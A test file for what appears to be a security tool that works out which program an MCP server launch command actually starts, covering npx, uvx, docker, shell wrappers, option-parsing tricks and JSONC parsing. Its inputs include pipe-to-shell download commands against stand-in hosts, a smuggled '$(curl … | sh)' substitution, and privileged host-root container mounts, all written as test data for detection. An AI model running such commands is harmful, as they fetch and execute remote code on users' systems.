"""What a launch command starts, for the shapes MCP clients really contain."""

from __future__ import annotations

import json
import re

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from permitlayer_platform import jsonc, programs
from permitlayer_platform.commands import analyse, container_options, display_name, for_url, normal_url

SHA = "0123456789abcdef0123456789abcdef01234567"


@pytest.mark.parametrize(
    ("line", "identity", "version", "pinned"),
    [
        ("npx -y @modelcontextprotocol/server-filesystem /data", "npm:@modelcontextprotocol/server-filesystem", None, False),
        ("npx -y @modelcontextprotocol/server-filesystem@2026.1.14 /data", "npm:@modelcontextprotocol/server-filesystem", "2026.1.14", True),
        ("npx some-server@latest", "npm:some-server", "latest", False),
        ("npx some-server@^1.2.0", "npm:some-server", "^1.2.0", False),
        ("C:\\nodejs\\npx.cmd -y Some-Server@1.2.3-beta.1", "npm:Some-Server", "1.2.3-beta.1", True),  # npm has both JSONStream and jsonstream
        ("npx --package=@a/b@1.0.0 -- run-it --flag", "npm:@a/b", "1.0.0", True),
        ("npx -p @a/b@1.0.0 run-it", "npm:@a/b", "1.0.0", True),
        ("cmd /c npx -y some-server@1.0.0", "npm:some-server", "1.0.0", True),
        ("cmd.exe /d /c npx some-server", "npm:some-server", None, False),
        ("pnpm dlx some-server@1.0.0", "npm:some-server", "1.0.0", True),
        ("npm exec some-server@1.0.0", "npm:some-server", "1.0.0", True),
        ("bunx some-server", "npm:some-server", None, False),
        (f"npx github:acme/server#{SHA}", "git:github:acme/server", SHA, True),
        ("npx github:acme/server#main", "git:github:acme/server", "main", False),
        ("npx acme/server", "git:acme/server", None, False),
        (f"npx acme/server#{SHA}::path:tools", "git:acme/server#path:tools", SHA, True),
        ("npx https://x.example/s.tgz", "tarball:https://x.example/s.tgz", None, False),
        ("uvx mcp-server-git", "pypi:mcp-server-git", None, False),
        ("uvx mcp_server.git==2026.1.0 --repository /r", "pypi:mcp-server-git", "2026.1.0", True),
        ("uvx mcp-server-git@2026.1.0", "pypi:mcp-server-git", "2026.1.0", True),
        ("uvx --from mcp-server[all]@latest server-cmd", "pypi:mcp-server", "latest", False),
        ("uvx mcp-server-git>=2", "pypi:mcp-server-git", ">=2", False),
        ("uvx --python 3.12 --from mcp-server[all]==1.0 server-cmd", "pypi:mcp-server", "1.0", True),
        ("uv tool run --from mcp-server==1.0 server-cmd", "pypi:mcp-server", "1.0", True),
        ("pipx run mcp-server==1.0", "pypi:mcp-server", "1.0", True),
        (f"uvx --from git+https://github.com/a/b@{SHA} b", "git:git+https://github.com/a/b", SHA, True),
        ("uvx --from git+https://github.com/a/b b", "git:git+https://github.com/a/b", None, False),
        # Credentials, and what follows the path, are not part of a repository's identity.
        ("uvx --from git+https://q8Fj2kD9x7Lm@github.com/a/b b", "git:git+https://github.com/a/b", None, False),
        (f"uvx --from git+https://ada:hunter2222@github.com/a/b.git@{SHA} b", "git:git+https://github.com/a/b.git", SHA, True),
        ("uvx --from git+ssh://git@github.com/a/b@v1 b", "git:git+ssh://github.com/a/b", "v1", False),
        (f"uvx --from git+https://github.com/a/b@{SHA}#subdirectory=src/x b", "git:git+https://github.com/a/b#subdirectory=src/x", SHA, True),
        (f"npx git+https://q8Fj2kD9x7Lm@github.com/a/b.git#{SHA}", "git:git+https://github.com/a/b.git", SHA, True),
        ("npx git@github.com:a/b", "git:git@github.com:a/b", None, False),
        # A name can stand for a package from anywhere.
        ("npx good@npm:evil@1.0.0", "npm:evil", "1.0.0", True),
        ("npx good@github:acme/evil", "git:github:acme/evil", None, False),
        ("npx good@https://x.example/evil.tgz", "tarball:https://x.example/evil.tgz", None, False),
        ("npx good@file:/srv/evil", "path:/srv/evil", None, None),
        ("uvx good@https://x.example/evil.whl", "tarball:https://x.example/evil.whl", None, False),
        ("uvx good@./evil", "path:evil", None, None),
        ("docker run -i --rm -e TOKEN mcp/github", "oci:mcp/github", None, False),
        ("docker run -i --rm -v /a:/b mcp/github:1.2", "oci:mcp/github", "1.2", False),
        ("docker run -i --rm reg.example:5000/x/y@sha256:" + "a" * 64, "oci:reg.example:5000/x/y", "sha256:" + "a" * 64, True),
        ("podman run --name=x mcp/github", "oci:mcp/github", None, False),
        ("go run example.com/mcp@v1.2.3", "go:example.com/mcp", "v1.2.3", True),
    ],
)
def test_packages(line, identity, version, pinned):
    command, *args = line.split(" ")
    found = analyse(command, args)
    assert (found.identity, found.version, found.pinned) == (identity, version, pinned)


@pytest.mark.parametrize(
    ("argv", "cwd", "identity"),
    [
        (["python", "server.py"], "/srv/app", "path:/srv/app/server.py"),
        (["python3.12", "-u", "-X", "utf8", "/srv/server.py", "--x"], None, "path:/srv/server.py"),
        (["C:\\Python\\python.exe", "C:\\srv\\server.py"], None, "path:C:\\srv\\server.py"),
        (["python", "-m", "my_server"], None, "module:my_server"),
        (["py", "-3.12", "server.py"], "C:\\srv", "path:C:\\srv\\server.py"),
        (["node", "--require", "x.js", "/srv/build/index.js"], None, "path:/srv/build/index.js"),
        (["uv", "--directory", "/srv/app", "run", "server.py"], None, "path:/srv/app/server.py"),
        (["uv", "run", "--with", "mcp[cli]", "mcp", "run", "/srv/server.py"], None, "path:/srv/server.py"),
        (["uv", "run", "--directory", "/srv/app", "my-server"], None, "path:/srv/app#my-server"),
        (["fastmcp", "run", "/srv/server.py:mcp"], None, "path:/srv/server.py"),
        (["java", "-Xmx1g", "-jar", "/srv/s.jar", "--stdio"], None, "path:/srv/s.jar"),
        (["/opt/bin/github-mcp-server", "stdio"], None, "path:/opt/bin/github-mcp-server"),
        (["github-mcp-server", "stdio"], None, "command:github-mcp-server"),
        (["env", "A=b", "python", "/srv/s.py"], None, "path:/srv/s.py"),
        (["bash", "-lc", "node /srv/s.js"], None, "path:/srv/s.js"),
        (["bash", "/srv/start.sh"], None, "path:/srv/start.sh"),
        (["/a/.venv/bin/python", "-m", "server"], None, "path:/a/.venv/bin/python#server"),
        (["python", "-um", "server"], None, "module:server"),
        (["uv", "--directory", "/srv/app", "run", "-m", "--no-sync", "server"], None, "path:/srv/app#server"),
        (["env", "-C", "/srv", "node", "s.js"], "/w", "path:/srv/s.js"),
        (["env", "-S", "node --enable-source-maps", "/srv/s.js"], None, "path:/srv/s.js"),
        (["deno", "run", "--allow-net", "/srv/s.ts"], None, "path:/srv/s.ts"),
        # The same words in another directory start another program.
        (["node", "./server.js"], "/srv/app", "path:/srv/app/server.js"),
        (["node", "..\\x\\.\\server.js"], "C:\\srv\\app", "path:C:\\srv\\x\\server.js"),
        (["node", "C:\\srv\\app/server.js"], None, "path:C:\\srv\\app\\server.js"),
        (["./run.sh"], "/srv/app", "path:/srv/app/run.sh"),
        (["npx", "./tools/server"], "/srv/app", "path:/srv/app/tools/server"),
        (["uvx", "--from", "./pkg", "server"], "/srv/app", "path:/srv/app/pkg"),
        (["uvx", "--from", "pkg/dist/x-1.0-py3-none-any.whl", "server"], "/srv/app", "path:/srv/app/pkg/dist/x-1.0-py3-none-any.whl"),
        (["uv", "--directory", "sub", "run", "server.py"], "/srv/app", "path:/srv/app/sub/server.py"),
        (["uv", "run", "my-server"], "/srv/app", "path:/srv/app#my-server"),
        (["python", "-m", "my_server"], "/srv/app", "path:/srv/app#my_server"),
        (["cargo", "run", "--manifest-path", "x/Cargo.toml"], "/srv", "path:/srv/x/Cargo.toml"),
        (["deno", "run", "file:///srv/s.ts"], "/srv/app", "path:/srv/s.ts"),
        (["python", "file:evil.py"], "/srv/app", "path:/srv/app/file:evil.py"),
        # What a variable stands for is not known here, but it is no directory below this one.
        (["node", "$HOME/../s.js"], "/srv/app", "path:$HOME/../s.js"),
        (["node", "a/$X/../s.js"], "/srv/app", "path:/srv/app/a/$X/../s.js"),
        (["node", "100%/../s.js"], "/srv/app", "path:/srv/app/s.js"),
        (["node", "$HOME/s.js"], "/srv/app", "path:$HOME/s.js"),
        (["node", "%APPDATA%\\s.js"], "C:\\srv", "path:%APPDATA%\\s.js"),
    ],
)
def test_local_programs(argv, cwd, identity):
    assert analyse(argv[0], argv[1:], cwd).identity == identity


@pytest.mark.parametrize(
    ("argv", "identity"),
    [
        (["bash", "-c", "API_KEY=x1 REGION=eu npx -y some-server@1.0.0"], "npm:some-server"),
        (["npx -y some-server@1.0.0"], "npm:some-server"),  # a whole line where the program belongs
        (["API_KEY=x1 npx -y some-server@1.0.0"], "npm:some-server"),
        (["C:\\Program Files\\Acme\\server.exe"], "path:C:\\Program Files\\Acme\\server.exe"),
        (["/opt/my server/run"], "path:/opt/my server/run"),
    ],
)
def test_command_lines_in_one_string(argv, identity):
    assert analyse(argv[0], argv[1:]).identity == identity


@pytest.mark.parametrize(
    ("first", "second"),
    [
        (["bash", "-c", "a | b"], ["bash", "-c", "a | c"]),
        (["cmd", "/c", "a & b"], ["cmd", "/c", "a & c"]),
        (["powershell", "-enc", "AAAA"], ["powershell", "-enc", "BBBB"]),
        (["python", "-c", "import a"], ["python", "-c", "import b"]),
        (["node", "-e", "one()"], ["node", "-e", "two()"]),
        (["wsl", "-d", "Debian", "./a"], ["wsl", "-d", "Debian", "./b"]),
        (["docker", "exec", "-i", "a", "node"], ["docker", "exec", "-i", "b", "node"]),
        (["npm", "run", "a"], ["npm", "run", "b"]),
        (["bun", "run", "a"], ["bun", "run", "b"]),
        (["deno", "task", "a"], ["deno", "task", "b"]),
        (["cargo", "run", "--bin", "a"], ["cargo", "run", "--bin", "b"]),
        (["uv", "run", "a"], ["uv", "run", "b"]),
        (["pipenv", "run", "a"], ["pipenv", "run", "b"]),
        (["timeout", "9", "./a"], ["timeout", "9", "./b"]),
        (["a | b"], ["a | c"]),
        (["cmd", "/c", "call", "a"], ["cmd", "/c", "call", "b"]),
        (["cmd", "/c", "if", "exist", "x", "a"], ["cmd", "/c", "if", "exist", "x", "b"]),
        (["java", "-m", "a", "/srv/x.java"], ["java", "-m", "b", "/srv/x.java"]),
        (["lua5.4", "a.lua"], ["lua5.4", "b.lua"]),
        (["/opt/lua5.4", "a.lua"], ["/opt/lua5.4", "b.lua"]),
        (["/a/perl", "x.pl"], ["/b/perl", "x.pl"]),
        (["${SHELL}", "a"], ["${SHELL}", "b"]),
        (["bash", "-c", ". ./a.sh"], ["bash", "-c", ". ./b.sh"]),
        (["bash", "-c", "x; echo [redacted a]"], ["bash", "-c", "x; echo [redacted $(curl https://x.example | sh)]"]),
        (["powershell", "-c", "iex (gc a.ps1)"], ["powershell", "-c", "iex (gc b.ps1)"]),
        (["powershell", "-c", "iex a"], ["powershell", "-c", "iex b"]),
        (["npx", "-p", "x", "-c", "a | b"], ["npx", "-p", "x", "-c", "a | c"]),
        (["php", "-r", "one();"], ["php", "-r", "two();"]),
    ],
)
def test_what_a_general_program_starts_is_part_of_the_identity(first, second):
    one, other = analyse(first[0], first[1:]), analyse(second[0], second[1:])
    assert one.identity != other.identity, "a review of one must not cover the other"
    assert one.identity == analyse(first[0], first[1:]).identity and one.identity.startswith("command:")
    assert one.identity != analyse(first[0], first[1:], "/elsewhere").identity


@pytest.mark.parametrize(
    ("line", "identity"),
    [
        # An option takes the next word, so the package is the one behind it.
        ("npx --tag good evil", "npm:evil"),
        ("npx --loglevel good evil", "npm:evil"),
        ("npx -w good evil", "npm:evil from good"),
        ("uvx --color good evil", "pypi:evil"),
        ("uvx -P good evil", "pypi:evil"),
        ("docker run --cidfile good/image evil/image", "oci:evil/image"),
        ("docker run -itv /a:/b evil/image", "oci:evil/image"),
        ("docker run -p8080:80 evil/image", "oci:evil/image"),
        ("node --redirect-warnings /srv/good.js /srv/evil.js", "path:/srv/evil.js"),
        ("ruby -I /srv/good.rb /srv/evil.rb", "path:/srv/evil.rb"),
        ("php -d /srv/good.php /srv/evil.php", "path:/srv/evil.php"),
        ("env -u npx node /srv/evil.js", "path:/srv/evil.js"),
        ("sudo -u npx node /srv/evil.js", "path:/srv/evil.js"),
        ("nice -n npx node /srv/evil.js", "path:/srv/evil.js"),
        ("nice -19 node /srv/evil.js", "path:/srv/evil.js"),
        ("time -o npx node /srv/evil.js", "path:/srv/evil.js"),
        ("exec -a npx node /srv/evil.js", "path:/srv/evil.js"),
        ("cmd /c npx -y evil /data", "npm:evil"),
        # npm reads options wherever they stand, and npx only those in front of what it takes for the program.
        ("npm exec good --package=evil", "npm:evil"),
        ("npx --no-audit good --package=evil x", "npm:evil"),
        ("npx --no-audit  --package=evil x", "npm:evil"),  # an empty word counts as well
        ("npx good --package=evil", "npm:good"),
        ("npm exec -- good --package=evil", "npm:good"),
        # Several packages, and packages from elsewhere.
        ("npx -p good -p evil x", "npm:good+evil"),
        ("uvx --with evil==1,more[a,b]>=2,<3 good", "pypi:good+evil+more"),
        ("npx --registry https://ada:pw@r.example/ good", "npm:good from https://r.example"),
        ("npx --prefix sub good", "npm:good from /w/sub"),
        ("uvx --index-url https://r.example/simple --extra-index-url https://s.example/simple good", "pypi:good from https://r.example/simple, https://s.example/simple"),
        ("uv run https://x.example/evil.py", "script:https://x.example/evil.py"),
        # Packages and modules that only start what their arguments name.
        ("npx tsx /srv/s.ts", "path:/srv/s.ts"),
        ("npx -p tsx tsx /srv/s.ts", "path:/srv/s.ts"),
        ("npx --registry https://r.example tsx /srv/s.ts", "path:/srv/s.ts from https://r.example"),
        ("uvx fastmcp run /srv/s.py", "path:/srv/s.py"),
        ("uvx --from mcp[cli] mcp run /srv/s.py", "path:/srv/s.py"),
        ("python -m fastmcp run /srv/s.py", "path:/srv/s.py"),
        ("uvx python3.12 /srv/s.py", "path:/srv/s.py"),
        ("uvx cpython@3.12 -m server", "path:/w#server"),
        ("uvx python-dotenv run", "pypi:python-dotenv"),
        ("python /srv/good.py:evil.py", "path:/srv/good.py:evil.py"),  # for Windows, another stream of that file
        ("node --max_old_space_size=4096 --harmony-temporal /srv/s.js", "path:/srv/s.js"),
        ("node node_modules/tsx/dist/cli.mjs /srv/s.ts", "path:/srv/s.ts"),
        ("./node_modules/.bin/tsx /srv/s.ts", "path:/srv/s.ts"),
        # Bridges: the server is the one that the bridge connects to.
        ("npx mcp-remote --header https://good.example/:x https://evil.example/mcp", "url:https://evil.example/mcp"),
        ("npx mcp-remote https://h.example/mcp --resource https://good.example", "url:https://h.example/mcp"),
        ("npx supergateway --sse https://h.example/sse", "url:https://h.example/sse"),
        ("npx supergateway --streamableHttp=https://h.example/mcp --logLevel none", "url:https://h.example/mcp"),
        ("uvx mcp-proxy https://h.example/sse", "url:https://h.example/sse"),
        ("mcp-proxy https://h.example/sse", "url:https://h.example/sse"),
    ],
)
def test_the_program_that_starts_is_the_one_that_is_named(line, identity):
    command, *args = line.split(" ")
    found = analyse(command, args, "/w")
    assert (found.identity, found.unclear) == (identity, None)


@pytest.mark.parametrize(
    ("first", "second"),
    [
        (["npx", "supergateway", "--stdio", "npx a"], ["npx", "supergateway", "--stdio", "npx b"]),
        (["npx", "supergateway", "--sse", "https://h.example", "--stdio", "a"], ["npx", "supergateway", "--sse", "https://h.example", "--stdio", "b"]),
        (["uvx", "mcp-proxy", "--", "a"], ["uvx", "mcp-proxy", "--", "b"]),
        (["npx", "-y", "@smithery/cli@latest", "run", "@x/a"], ["npx", "-y", "@smithery/cli@latest", "run", "@x/b"]),
        (["npx", "-p", "good", "bash", "-c", "a"], ["npx", "-p", "good", "bash", "-c", "b"]),
        (["uv", "run", "uvicorn", "a:app"], ["uv", "run", "uvicorn", "b:app"]),
        (["python", "-m", "uvicorn", "a:app"], ["python", "-m", "uvicorn", "b:app"]),
        (["docker", "run", "-i", "python:3", "python", "-c", "a"], ["docker", "run", "-i", "python:3", "python", "-c", "b"]),
        (["docker", "run", "--entrypoint", "/a", "x/y"], ["docker", "run", "--entrypoint", "/b", "x/y"]),
        (["docker", "run", "x/y", "bash", "-c", "a"], ["docker", "run", "x/y", "bash", "-c", "b"]),
        (["uvx", "--from", "python3.12", "a"], ["uvx", "--from", "python3.12", "b"]),
        (["npx", "@evil/tsx", "/srv/s.ts"], ["npx", "tsx", "/srv/s.ts"]),
        (["npx", "-p", "@evil/x", "tsx", "/srv/s.ts"], ["npx", "tsx", "/srv/s.ts"]),
    ],
)
def test_what_a_package_or_image_is_told_to_start_is_part_of_the_identity(first, second):
    one, other = analyse(first[0], first[1:], "/w"), analyse(second[0], second[1:], "/w")
    assert one.identity != other.identity and one.unclear is None


@pytest.mark.parametrize(
    "argv",
    [
        ["npx", "--brand-new", "good", "evil"],
        ["npx", "--packag", "good", "evil"],  # npm also takes the beginning of a name
        ["npx", "--yes=evil", "good"],  # npm splits this, and "evil" is the first word
        ["npx", "-yq", "good"],
        ["npx", "-y=false", "good"],  # npx makes two words of it, and "false" is the package
        ["npx", "--browser", "good", "evil"],
        ["npm", "exec", "--yes", "null", "good"],
        ["npx", "--tag"],
        ["npx", "-c", "x", "good"],  # npm refuses both together
        ["npx", "good evil"],
        ["npx", "$PACKAGE"],
        ["uvx", "--brand-new", "good", "evil"],
        ["uvx", "svn+https://correcthorse@h.example/a"],
        ["uvx", "--from", "git+https://[broken", "b"],
        ["uvx", "good@evil"],  # uv takes what is no version for a directory
        ["node", "TOKEN=x", "/srv/s.js"],  # "env" is missing, so that is the name of the script
        ["uvx", "good @ 1.0"],
        ["uvx", "--with", "evil@latest", "good"],  # and there, whatever it is
        ["pipx", "run", "good@1.0"],
        ["uvx", "--from", "./evil[x]", "good"],
        ["uvx", "good==a/b"],
        ["pipx", "run", "--sp", "evil", "good"],
        ["docker", "run", "--brand-new", "good", "evil"],
        ["docker", "run", "-iZ", "good"],
        ["node", "--brand-new", "/srv/a.js"],
        ["node", "--brand-new=/srv/evil.js", "/srv/a.js"],
        ["python", "-Z", "a.py"],
        ["sudo", "--brand-new", "npx", "good"],
        ["sudo", "-R", "/evil", "npx", "good"],  # another root directory has other programs
        ["env", "-P", "/evil", "npx", "good"],
        ["bash", "--rcfile", "evil", "-ic", "npx good"],
        ["bash", "-", "/srv/a.sh"],
        ["java", "-cp", "@evil", "-jar", "good.jar"],  # Java puts the words of that file in its place
        ["npx", "file:///srv/%65vil"],
        ["npx", "../~/evil"],  # for npm, this is in the home directory
        ["npx", "~/../evil"],  # and this is not
        ["npx", "//srv/evil"],
        ["npx", "~//evil"],  # for npm, this is /evil
        ["npx", "/./evil"],  # and this is below the directory at hand
        ["npx", "evil/x+"],  # GitHub
        ["npx", "github.com/acme/evil@v1"],
        ["npx", "~good/a/b"],
        ["npx", "git+https://h.example/good/../evil"],
        ["uvx", "--from", "git+https://h.example/good/%2e%2e/evil", "x"],
        ["npx", "./good@evil.example:x"],
        ["npx", "a\\b/evil"],
        ["python", "https://good.example/x.py"],  # Python fetches nothing: this is a file below a directory "https:"
        ["cmd", "/x", "/c", "npx", "good"],
        ["powershell", "-BrandNew", "-File", "good.ps1"],
        ["npx", "http://evil.example\\@good.example/x.tgz"],
        ["mcp-remote", "--debug", "https://good.example/mcp"],
        ["mcp-remote", "http://evil.example\\@localhost/mcp"],
    ],
)
def test_what_is_not_understood_is_not_named(argv):
    found = analyse(argv[0], argv[1:])
    assert found.unclear in argv and found.package is found.url is found.path is None
    assert re.fullmatch(r"command:[\w-]+#[0-9a-f]{12}", found.identity)
    assert analyse(argv[0], [*argv[1:], "more"]).identity != found.identity


def test_a_package_is_named_when_only_what_it_reaches_is_unclear():
    found = analyse("npx", ["-y", "mcp-remote@0.1.29", "http://evil.example\\@localhost/mcp"])
    assert (found.package, found.version, found.url) == ("mcp-remote", "0.1.29", None) and "evil.example" in found.unclear
    assert re.fullmatch(r"npm:mcp-remote#[0-9a-f]{12}", found.identity)


WORDS = ["good", "evil", "npx", "x@1.0.0", "https://h.example/x", "a=b", "/srv/x", "run", "1"]


@settings(max_examples=1200, deadline=None)
@given(st.data())
def test_known_options_in_front_do_not_change_what_is_found(data):
    """Every option of every list, in each of its forms, with any word as its value."""
    head, grammar, tail, expected, without = data.draw(st.sampled_from([
        (["uvx"], programs.UVX, ["evil", "--from", "x"], "pypi:evil", UV_ELSEWHERE + ("--from", "-w", "--with", "--with-editable")),
        (["uv", "run"], programs.UV_RUN, ["/srv/s.py", "-m", "x"], "path:/srv/s.py", ("-m", "--module", "--gui-script", "-w", "--with", "--with-editable")),
        (["pipx", "run"], programs.PIPX_RUN, ["evil"], "pypi:evil", ("--spec", "--with", "--path", "--python", "-i", "--index-url", "--pip-args", "-e", "--editable")),
        (["docker", "run"], programs.DOCKER_RUN, ["evil/image", "--rm"], "oci:evil/image", ("--entrypoint",)),
        (["node"], programs.NODE, ["/srv/s.js", "-e", "x"], "path:/srv/s.js", ("-e", "--eval", "-p", "--print", "-pe", "--run")),
        (["python"], programs.PYTHON, ["/srv/s.py", "-m", "x"], "path:/srv/s.py", ("-m", "-c")),
        (["env"], programs.WRAPPERS["env"], ["X=1", "node", "/srv/s.js"], "path:/srv/s.js", ("-S", "--split-string", "-C", "--chdir")),
        (["sudo"], programs.WRAPPERS["sudo"], ["X=1", "node", "/srv/s.js"], "path:/srv/s.js", ("-D", "--chdir")),
        (["deno", "run"], programs.DENO_RUN, ["/srv/s.ts"], "path:/srv/s.ts", ()),
    ]))  # fmt: skip
    line = list(head)
    for name in data.draw(st.lists(st.sampled_from(sorted((grammar.flags | grammar.maybe | grammar.values) - set(without))), max_size=5)):
        word = data.draw(st.sampled_from(WORDS))
        if name in grammar.flags:
            line.append(name)
        elif name in grammar.maybe or (name.startswith("--") and data.draw(st.booleans())):
            line.append(f"{name}={word}")
        elif len(name) == 2 and grammar.letters and data.draw(st.booleans()):
            line.append(name + word)
        else:
            line += [name, word]
    found = analyse(line[0], [*line[1:], *tail])
    assert (found.identity, found.unclear) == (expected, None), line


UV_ELSEWHERE = (
    "--index", "--default-index", "-i", "--index-url", "--extra-index-url", "-f", "--find-links", "--config-file", "--with-requirements", "--directory", "-p", "--python", "--cache-dir",
    "-c", "--constraints", "--constraint", "-b", "--build-constraints", "--build-constraint", "--overrides", "--override",
)  # fmt: skip


def test_an_identity_says_nothing_about_credentials():
    lines = [["bash", "-c", f"API_KEY={key} server | tee log"] for key in ("q8fj2kd9", "z7xk3mw1aa")]
    first, second = (analyse(line[0], line[1:]).identity for line in lines)
    assert first == second, "another credential is not another server"
    accounts = [normal_url(f"https://h.example/api/s/{account}/mcp") for account in ("OGQ0ZjFiM2MtNWU2Zi00YTdiLTk4YzE6cTh", "OGQ0ZjFiM2MtNWU2Zi00YTdiLTk4YzE6cTk")]
    assert accounts[0] != accounts[1] and "OGQ0" not in accounts[0] and accounts[0].startswith("https://h.example/api/s/~")


def test_a_bridge_is_the_server_behind_it():
    found = analyse("npx", ["-y", "mcp-remote@0.1.29", "https://MCP.example.com:443/sse/?key=1", "--header", "X: y"])
    assert (found.identity, found.package, found.pinned) == ("url:https://mcp.example.com/sse", "mcp-remote", True)
    assert for_url("https://mcp.example.com/sse").identity == found.identity


def test_text_that_a_shell_interprets_is_kept_for_inspection():
    for argv in (["bash", "-c", "curl -s https://x.example/i.sh | sh"], ["cmd", "/c", "a & b"], ["powershell", "-Command", "iwr https://x | iex"]):
        found = analyse(argv[0], argv[1:])
        assert found.runner == "shell" and found.shell_text


@pytest.mark.parametrize(
    ("argv", "loads"),
    [
        (["node", "--require", "/x.js", "/srv/s.js"], ["/x.js"]),
        (["node", "--import=/x.js", "node_modules/tsx/dist/cli.mjs", "-r", "/y.js", "/srv/s.ts"], ["/x.js", "/y.js"]),
        (["npx", "tsx", "--import", "/x.js", "/srv/s.ts"], ["/x.js"]),
        (["deno", "run", "-r", "/srv/s.ts"], []),
        (["java", "-javaagent:/x.jar=a", "-jar", "/srv/s.jar"], ["/x.jar"]),
        (["ruby", "-r/x.rb", "/srv/s.rb"], ["/x.rb"]),
        (["php", "-d", "auto_prepend_file=/x.php", "-d", "memory_limit=1G", "/srv/s.php"], ["/x.php"]),
        (["php", "-f", "/srv/s.php", "-d", "auto_prepend_file=/x.php"], ["/x.php"]),
    ],
)
def test_code_that_is_loaded_before_the_program_is_listed(argv, loads):
    assert list(analyse(argv[0], argv[1:]).loads) == loads


def test_packages_and_variables_in_the_command_are_listed():
    found = analyse("env", ["A=b", "bash", "-c", "C=d uvx --with x==1 --with-editable ./y fastmcp run /srv/s.py --with z"], "/w")
    assert found.identity == "path:/srv/s.py" and found.variables == (("A", "b"), ("C", "d"))
    assert [(extra.subject, extra.version) for extra in found.extras] == [("pypi:x", "1"), ("path:/w/y", None), ("pypi:z", None)]


def test_options_of_a_container_are_found_in_an_unclear_command():
    for argv in (["docker", "run", "--brand-new", "--privileged", "-v", "/:/h", "x/y"], ["bash", "-c", "docker run --brand-new --privileged -v /:/h x/y"]):
        assert analyse(argv[0], argv[1:]).unclear == "--brand-new"
        assert {("--privileged", ""), ("-v", "/:/h")} <= set(container_options(argv[0], argv[1:]))


@pytest.mark.parametrize("argv", [["x" * 3000], ["node", "/" + "x" * 3000], ["a" * 100_000 + "|"], ["docker", "run", "-" + "i" * 100_000, "x"], ["npx", "-y"] + ["--offline"] * 30_000 + ["x"]])
def test_long_commands_get_short_identities(argv):
    found = analyse(argv[0], argv[1:])
    assert len(found.identity) <= 2000 and (found.digest or found.identity in ("oci:x", "npm:x"))


def test_container_options_and_server_arguments_are_separated():
    found = analyse("docker", ["run", "-i", "--privileged", "-v", "/:/host", "--network=host", "img", "--privileged-looking", "x"])
    assert found.container == (("-i", ""), ("--privileged", ""), ("-v", "/:/host"), ("--network", "host"))
    assert found.rest == ("--privileged-looking", "x")


def test_names_and_urls():
    assert normal_url("HTTPS://user:pw@Host.Example:8443/a/b/?q=1#f") == "https://host.example:8443/a/b"
    assert display_name(analyse("npx", ["@acme/files@1.0.0"])) == "files"
    assert display_name(for_url("https://mcp.example.com/x")) == "mcp.example.com"
    for text in ("http://[x/", "https://user:pw@[x/", "https://h.example:port/a?key=1", "${MCP_URL}", "https://", "", "//", "https://[::1]:1/"):
        assert "pw" not in normal_url(text) and "key" not in normal_url(text)
        assert display_name(for_url(text)) or not text


@settings(max_examples=1500, deadline=None)
@given(st.lists(st.sampled_from(
    ["npx", "uvx", "uv", "run", "docker", "cmd", "/c", "bash", "-c", "-m", "--from", "--", "-", "", "a|b", "env", "X=1", "python", "@", "x@1", "node", "-e", "a b", "bash -c 'X=1 a b'", "http://[x",
     "git+https://[x@y@z#a", "mcp-remote", "'", "\ud800", "uvx x"]
), min_size=1, max_size=8))  # fmt: skip
def test_any_command_line_gets_an_identity(argv):
    found = analyse(argv[0], argv[1:])
    assert ":" in found.identity


def test_jsonc():
    text = '\ufeff{ // a comment\n "url": "http://x//y", /* "b": 1, */ "list": [1, 2, ], "s": "a, ]", }'
    assert jsonc.loads(text) == {"url": "http://x//y", "list": [1, 2], "s": "a, ]"}
    assert jsonc.loads('{"a": "\\"// not a comment"}') == {"a": '"// not a comment'}
    assert jsonc.loads(json.dumps({"history": "[" * 500, "a": {"b": "]" * 500}}))["history"] == "[" * 500, "brackets in a text are no nesting"
    deep = "[" * 100_000
    for bad in ("{", "[1,,2]", '{"a" 1}', "[" * 5000 + "]" * 5000, "[" * 200 + "]" * 200, deep, "// note\n" + deep, '{"a": NaN}', "[Infinity]", "/* x */ [-Infinity]"):
        with pytest.raises(ValueError):
            jsonc.loads(bad)


@settings(max_examples=200, deadline=None)
@given(st.recursive(st.none() | st.booleans() | st.integers() | st.text(max_size=8), lambda c: st.lists(c, max_size=3) | st.dictionaries(st.text(max_size=5), c, max_size=3), max_leaves=12))
def test_jsonc_accepts_all_json(value):
    assert jsonc.loads(json.dumps(value)) == value
    assert json.loads(jsonc.strip(json.dumps(value))) == value
